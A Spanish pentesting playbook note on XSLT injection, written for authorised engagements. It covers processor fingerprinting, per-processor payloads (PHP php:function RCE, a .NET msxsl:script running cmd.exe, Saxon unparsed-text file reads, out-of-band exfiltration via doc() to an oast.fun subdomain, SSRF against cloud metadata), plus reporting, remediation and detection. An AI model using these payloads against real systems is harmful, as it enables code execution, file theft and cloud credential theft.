---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Server-Side/XSLT
  - Tipo/Playbook
Descripción: "El procedimiento de principio a fin: el procesador se identifica con system-property antes de cualquier payload, porque ninguno es portable"
Fecha de actualización: 2026-12-29
Nota previa: "[[03 - Prevención y detección de XSLT]]"
Nota siguiente: ""
Area: "[[XSLT.base|XSLT]]"
---

Las cuatro notas anteriores explican la técnica. Esta es la capa que falta: <mark style="background: #ADCCFFA6;">qué hacer, en qué orden, y qué rama tomar según el procesador</mark>. Para tenerla abierta durante un engagement.

La regla que gobierna todo: <mark style="background: #FF5582A6;">**no existe "el payload de XSLT"**</mark>. El estándar deja a cada implementación decidir qué puede tocar del exterior, así que `php:function`, `unparsed-text()` y la reflexión de Java son tres mundos distintos. Identificar el procesador no es un paso previo recomendable: es el que decide si hay ataque.

# El flujo

```mermaid
flowchart TD
    A["Un campo acaba en<br>una transformación XML"] --> B["1 · ¿Entra en los DATOS<br>o en la HOJA XSL?"]
    B -->|"Datos"| Z["No es XSLT injection<br>→ mirar XXE"]
    B -->|"Hoja, o no se sabe"| C["2 · Sonda:<br>&lt;xsl:value-of select=\"system-property('xsl:version')\"/&gt;"]
    C --> D{"¿devuelve un número?"}
    D -->|"No / literal"| Y["Probar a cerrar el contexto;<br>si nada → cerrar"]
    D -->|"1.0 / 2.0 / 3.0"| E["3 · Identificar vendor"]
    E --> F{"xsl:vendor?"}
    F -->|"libxslt"| G["PHP o Python/lxml<br>→ ¿php:function?"]
    F -->|"Saxonica"| H["Saxon 2.0/3.0<br>→ unparsed-text()"]
    F -->|"Microsoft"| I[".NET → msxsl:script"]
    F -->|"Apache / Xalan"| J["Java → reflexión"]
    G --> K{"¿registerPHPFunctions?"}
    K -->|"Sí"| L["4a · RCE directa"]
    K -->|"No"| M["4b · document() → SSRF"]
    H --> N["4c · unparsed-text() → LFI<br>+ doc() → SSRF"]
    I --> O["4d · msxsl:script → RCE"]
    J --> P["4e · Runtime.exec → RCE"]
    L --> Q["5 · Reporte"]
    M --> Q
    N --> Q
    O --> Q
    P --> Q
```

# 1 · ¿Dónde cae la entrada?

| Aterriza en | Es |
| - | - |
| El **XML de datos** | <mark style="background: #FFB8EBA6;">No es XSLT injection</mark> → mirar [[14 - Introducción a XXE\|XXE]] |
| La **hoja XSL** | XSLT injection |
| Un **parámetro** (`xsl:param` + `setParameter`) | Correctamente parametrizado: no hay bug |

El indicio más fiable en caja negra es funcional: si un valor que tú controlas aparece como **estructura** de la salida (el título de una columna, el orden, el formato) y no solo como contenido de una celda, estás en la hoja.

# 2 · Confirmar e identificar la versión

```xml
<xsl:value-of select="system-property('xsl:version')"/>
<xsl:value-of select="system-property('xsl:vendor')"/>
<xsl:value-of select="system-property('xsl:vendor-url')"/>
```

| `xsl:version` | Qué abre |
| - | - |
| `1.0` | <mark style="background: #FFB8EBA6;">Sin `unparsed-text()`</mark>; `document()` sí |
| `2.0` / `3.0` | `unparsed-text()`, `doc()`, regex nativa |

## Señales

| `xsl:vendor` | Procesador | Vía principal |
| - | - | - |
| `libxslt` | PHP (`XSLTProcessor`) o Python (`lxml`) | <mark style="background: #FF5582A6;">`php:function` si está registrado</mark> |
| `SAXON` / `Saxonica` | Saxon (Java/.NET) | `unparsed-text()` + `doc()` |
| `Microsoft` | .NET `XslCompiledTransform` | `msxsl:script` |
| `Apache Software Foundation` | Xalan (Java) | Reflexión Java |

> [!important]+ Esta sonda es gratis y decide todo
> Tres peticiones que no tocan el sistema de ficheros, no salen a la red y no ejecutan nada, y que te dicen **exactamente** qué catálogo de `payloads` aplica. <mark style="background: #8000E1A6;">Probar `php:function` contra Saxon o `unparsed-text()` contra libxslt 1.0 son excepciones en el log del cliente a cambio de cero información</mark> — y el error de interpretación clásico: concluir "hay un filtro" cuando lo que hay es un procesador que no tiene esa función.

# 3-4 · Escalar según el procesador

## PHP / libxslt

```xml
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:php="http://php.net/xsl">
  <xsl:template match="/">
    <xsl:value-of select="php:function('system','id')"/>
  </xsl:template>
</xsl:stylesheet>
```

> [!warning]+ El payload no ejecuta sin su declaración de namespace
> `php:function(...)` sin `xmlns:php="http://php.net/xsl"` en el elemento raíz **no hace nada**, y el fallo parece un filtro. <mark style="background: #FF5582A6;">Si solo controlas un fragmento de la hoja y no su raíz, comprueba si el namespace ya está declarado</mark> antes de dar el vector por cerrado — y si no lo está, el vector no existe por mucho que insistas. Es la causa número uno de "php:function no me funciona".
>
> Y la condición de fondo: hace falta que la aplicación llame a `registerPHPFunctions()`. Sin esa llamada no hay RCE, solo `document()`.

## Saxon (2.0/3.0)

```xml
<xsl:value-of select="unparsed-text('/etc/passwd')"/>
<xsl:value-of select="doc(concat('http://',$dato,'.ID.oast.fun/'))"/>
```

<mark style="background: #FFB86CA6;">`unparsed-text()` es lectura de ficheros arbitrarios en una línea</mark>, y `doc()` con el dato embebido en el subdominio es exfiltración out-of-band.

## .NET

```xml
<msxsl:script implements-prefix="user" language="C#">
  public string Run(string c){ System.Diagnostics.Process.Start("cmd.exe","/c "+c); return ""; }
</msxsl:script>
```

Requiere que la transformación se haya creado con `enableScript: true`, que **no** es el valor por defecto en `XsltSettings`.

## Todos: `document()` para SSRF

```xml
<xsl:value-of select="document('http://ID.oast.fun/')"/>
<xsl:value-of select="document('http://169.254.169.254/latest/meta-data/')"/>
```

> [!warning]+ `document()` falla en silencio
> Un `document()` que no resuelve **no lanza error**: devuelve el conjunto vacío y la plantilla sigue. Así que "no pasó nada" no distingue entre *el vector no existe* y *la petición salió pero no se refleja*. <mark style="background: #8000E1A6;">Confirma siempre con el Collaborator, no con la respuesta</mark>.

# 5 · Reporte

| Pieza | Por qué el triaje la pide |
| - | - |
| Petición cruda + la salida de `system-property` | Reproducibilidad **y** prueba del procesador |
| **Procesador y versión** | Fija la severidad: lectura de ficheros ≠ RCE |
| Si es PHP: si `registerPHPFunctions()` está activo | Es la diferencia entre SSRF y RCE |
| PoC mínima (`id`, o la primera línea de `/etc/passwd`) | Suficiente |
| Log del Collaborator para la SSRF | Prueba el vector que no se refleja |
| Corrección | <mark style="background: #FF5582A6;">`setParameter()` en vez de concatenar</mark>, más las preferencias de libxslt → [[03 - Prevención y detección de XSLT\|nota 03]] |
| Detección recomendada | Alertar ante `<xsl:` o `system-property` en la entrada: cero FP |

> [!danger]+ Alcance
> `php:function('system',...)`, `msxsl:script` y la reflexión de Java son **RCE**: confirma con `id` y para. `unparsed-text()` y `document('file://...')` leen ficheros del servidor: una línea basta. Y `document()` contra `169.254.169.254` devuelve credenciales cloud válidas — demuestra el acceso con la ruta base y no las uses.

# Criterio de abandono

- `system-property('xsl:version')` no devuelve nada en ningún punto → la entrada no está en la hoja. Prueba a cerrar el contexto (`"/>`) una vez y cierra.
- Es libxslt **sin** `registerPHPFunctions()` y `document()` no sale a la red → el techo es fuga de estructura. Reporta la inyección con ese alcance.
- Es `1.0` y buscas `unparsed-text()` → no es un filtro, la función no existe. Vuelve al catálogo correcto.
- La aplicación usa `setParameter()` → no hay bug, y conviene decirlo: es la implementación correcta.

> [!info]+ Notas que sostienen cada paso
> [[00 - Inyección XSLT|00 · datos vs hoja de estilos]] · [[01 - Fingerprinting y capacidades del procesador XSLT|01 · system-property y capacidades]] · [[02 - Explotación de XSLT - lectura, SSRF y RCE|02 · los payloads por procesador]] · [[03 - Prevención y detección de XSLT|03 · corrección]].
